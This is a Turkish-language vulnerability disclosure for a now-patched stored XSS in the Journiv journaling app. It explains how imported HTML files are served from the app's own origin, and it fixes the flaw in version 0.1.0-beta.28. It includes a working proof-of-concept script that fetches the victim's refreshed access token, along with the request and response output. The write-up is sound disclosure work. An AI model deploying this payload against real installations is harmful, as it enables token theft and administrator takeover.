---
title: "Stored XSS via HTML files in Journiv import allows access token theft"
short_title: "Journiv · stored XSS → token"
slug: journiv-import-stored-xss
advisory_id: "GHSA-3h7f-xrwc-q6vv"
advisory_url: "https://github.com/journiv/journiv-app/security/advisories/GHSA-3h7f-xrwc-q6vv"
product: "Journiv"
affected: "<= 0.1.0-beta.27"
fixed: "0.1.0-beta.28"
severity: "high"
cvss: "7.3"
cvss_vector: "CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:U/C:H/I:H/A:N"
cwe: "CWE-79"
status: "Patched"
date: 2026-12-13 21:02:26 +0300
tags: [xss, stored-xss, file-upload, token-theft, open-source]
description: "Journiv'in içe aktarma özelliği dosya türünü denetlemediği için HTML dosyaları uygulamayla aynı origin'den sunuluyor. Bağlantıyı açan kullanıcının access token'ı ele geçirilebiliyor."
timeline:
  - date: 2026-12-13
    event: "Zafiyet, GitHub üzerinden geliştiriciye özel olarak bildirildi"
  - date: 2026-12-13
    event: "Düzeltmeyi içeren 0.1.0-beta.28 sürümü yayımlandı"
  - date: 2026-12-13
    event: "GHSA-3h7f-xrwc-q6vv herkese açık olarak yayımlandı"
---

## Özet

[Journiv](https://github.com/journiv/journiv-app), normal medya yükleme akışında yalnızca izin verilen dosya uzantılarını kabul ediyor. İçe aktarma akışında ise bu kontrol yok. Bir kullanıcı, dışa aktardığı arşive `.html` dosyası ekleyip geri yüklediğinde dosya medya olarak saklanıyor ve `/media` altından `text/html` olarak sunuluyor.

Dosya uygulamayla aynı origin'de açıldığı için içindeki script, bağlantıyı açan kullanıcının oturumuyla istek gönderebiliyor ve access token'ını alabiliyor. Kurban yöneticiyse saldırgan yönetici erişimi kazanıyor.

## Etkilenen bileşen

| Alan | Bilgi |
|---|---|
| **Sürümler** | `0.1.0-beta.27` ve öncesi |
| **Ön koşul** | Sıradan bir hesap ve kurbanın bir bağlantıyı açması |
| **Giriş noktası** | `POST /api/v1/import/upload`, `source_type=journiv` |
| **Test ortamı** | Resmî Docker imajı, React web istemcisi, Chrome |

## Teknik ayrıntılar

Zafiyet tek bir hatadan değil, birbirini tamamlayan dört davranıştan oluşuyor.

### 1. İçe aktarma uzantıyı denetlemiyor

Dosya, arşivdeki adından gelen uzantıyla saklanıyor. Normal yükleme akışındaki `allowed_file_extensions` kontrolü burada uygulanmıyor:

```python
# app/services/import_service.py
extension=source_path.suffix,
```

### 2. Medya klasörü kimlik doğrulaması olmadan sunuluyor

```python
# app/main.py
app.mount("/media", StaticFiles(directory=str(media_path)), name="media")
```

`.html` uzantılı dosyanın yanıtı `content-type: text/html; charset=utf-8` oluyor.

### 3. CSP satır içi script'e izin veriyor

`script-src` yönergesinde `'unsafe-inline'` bulunduğu için CSP, dosyadaki script'i durdurmuyor.

### 4. Refresh çerezi aynı origin'den gönderiliyor

`journiv_refresh` çerezi `SameSite=Lax` ve `Path=/api/v1/auth` ile tanımlı. Aynı origin'den yapılan `fetch` isteğine ekleniyor ve `/api/v1/auth/refresh` yeni access token'ı yanıt gövdesinde döndürüyor. Script'in çerezi okuması gerekmiyor, yanıtı okuması yetiyor.

## Kavram kanıtı (PoC)

Testi kendi kurduğum yerel ortamda, test hesaplarıyla yaptım. A kullanıcısı yönetici, B kullanıcısı saldırgan.

B, kendi dışa aktarma arşivine `poc.html` adlı bir medya kaydı ekliyor. `checksum` değeri 64 adet sıfır olduğu için dosyanın adresi önceden biliniyor:

```html
<script>
fetch('/api/v1/auth/refresh', {
  method: 'POST',
  credentials: 'include',
  headers: {'Content-Type': 'application/json'},
  body: '{}'
})
  .then(r => r.text())
  .then(t => document.body.innerText = t);
</script>
```

Arşiv geri yüklendikten sonra dosyaya oturum açmadan erişilebiliyor:

```http
GET /media/<B_UUID>/images/000…000.html HTTP/1.1
Host: localhost:8000

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8
```

A, web arayüzünden normal şekilde giriş yapıp bu bağlantıyı açtığında sayfada kendi token'ı görünüyor:

```json
{"access_token":"eyJ...","token_type":"bearer"}
```

JWT içindeki `sub` alanı A'nın kullanıcı kimliğiyle eşleşiyor.

> **NOT** PoC token'ı yalnızca ekrana yazıyor. Gerçek bir saldırıda script aynı değeri sessizce saldırganın sunucusuna gönderebilirdi.
{: .note }

## Etki

- Kurbanın geçerli access token'ı ele geçiriliyor, bu da günlüklerine tam erişim demek.
- Script, token'ı dışarı çıkarmadan da kurban adına doğrudan API çağrısı yapabiliyor.
- Kurban yöneticiyse saldırgan yönetici uç noktalarını kullanabiliyor.

## Düzeltme

`0.1.0-beta.28` hem dosyanın saklanmasını hem de sunulmasını ele alıyor:

1. **İçe aktarma:** Dosyanın gerçek içerik türü denetleniyor ve izin verilmeyen türler atlanıyor. Saklanan uzantı, öncelikle dosya adından değil algılanan MIME türünden belirleniyor.
2. **Sunum:** `/media/` altındaki yanıtlara script çalışmasını engelleyen başlıklar ekleniyor. Böylece güncellemeden önce saklanmış dosyalar da etkisiz kalıyor.

```http
Content-Security-Policy: default-src 'none'; sandbox
X-Content-Type-Options: nosniff
```

> **ÖNERİ** Journiv kullanıyorsan `0.1.0-beta.28` veya daha yeni bir sürüme geç.
{: .tip }

## Çıkarımlar

- Aynı veriyi kabul eden her yol aynı doğrulamadan geçmeli. Yükleme akışındaki izin listesi, içe aktarma akışını korumuyor.
- Kullanıcı dosyaları mümkünse ayrı bir origin'den, değilse `sandbox` CSP ve `nosniff` ile sunulmalı.
- `HttpOnly` çerez token hırsızlığını tek başına önlemiyor. Yenileme uç noktası token'ı yanıt gövdesinde döndürüyorsa aynı origin'deki bir XSS onu yine okuyabilir.

Aynı içe aktarma akışındaki diğer bulgum: [Journiv import path traversal](/research/journiv-import-path-traversal/).
